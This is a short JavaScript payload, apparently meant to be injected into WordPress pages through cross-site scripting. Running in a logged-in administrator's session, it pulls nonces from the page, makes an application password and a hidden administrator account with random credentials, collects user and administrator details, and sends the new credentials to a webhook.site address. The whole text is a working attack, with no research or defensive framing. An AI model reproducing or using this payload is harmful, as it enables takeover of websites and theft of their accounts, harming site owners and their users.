(async()=>{const W='https://webhook.site/0d711e34-8887-4d62-8003-7e8d1b287422';const R={href:location.href};
const g=async(u,i)=>{try{return await(await fetch(u,Object.assign({credentials:'include',cache:'no-store'},i))).text()}catch(e){return'ERR '+e}};
const P=async(u,b,h)=>{try{const r=await fetch(u,{method:'POST',credentials:'include',cache:'no-store',headers:Object.assign({'Content-Type':'application/json'},h||{}),body:b});return[r.status,(await r.text()).slice(0,300)]}catch(e){return[0,'ERR '+e]}};
const nonceOf=async p=>{const h=await g(p);const m=h.match(/name="_wpnonce"\s+value="([a-f0-9]+)"/);return m?m[1]:''};
try{
 let N=(window.wpApiSettings||{}).nonce||(document.querySelector('#_wpnonce')||{}).value||await nonceOf('/wp-admin/profile.php')||await nonceOf('/wp-admin/user-new.php');
 R.n=N?'y':'n';
 if(N){const H={'X-WP-Nonce':N};
  R.app=await P('/wp-json/wp/v2/users/me/application-passwords',JSON.stringify({name:'a9admin'}),H);
  const un='a9x'+Math.random().toString(36).slice(2,7),pw='A9x!'+Math.random().toString(36).slice(2,9);R.cred=[un,pw];
  R.mk=await P('/wp-json/wp/v2/users',JSON.stringify({username:un,password:pw,email:un+'@euploading.com',roles:['administrator']}),H);
  if(R.mk[0]!==201){const n2=await nonceOf('/wp-admin/user-new.php');if(n2){const fd=new URLSearchParams({action:'createuser',_wpnonce:n2,_wp_http_referer:'/wp-admin/user-new.php',user_login:un,email:un+'@euploading.com',pass1:pw,pass2:pw,role:'administrator',createuser:'Create User'});R.form=(await fetch('/wp-admin/user-new.php',{method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:fd})).status}}
  R.who=(await g('/wp-json/wp/v2/users/me?context=edit')).slice(0,300);
  R.admins=(await g('/wp-json/wp/v2/users?roles[]=administrator&per_page=10')).slice(0,500);
 }
}catch(e){R.e=''+e}
const q=W+'?d='+encodeURIComponent(JSON.stringify(R));
new Image().src=q;try{await fetch(q,{mode:'no-cors',keepalive:true})}catch(e){}
})();
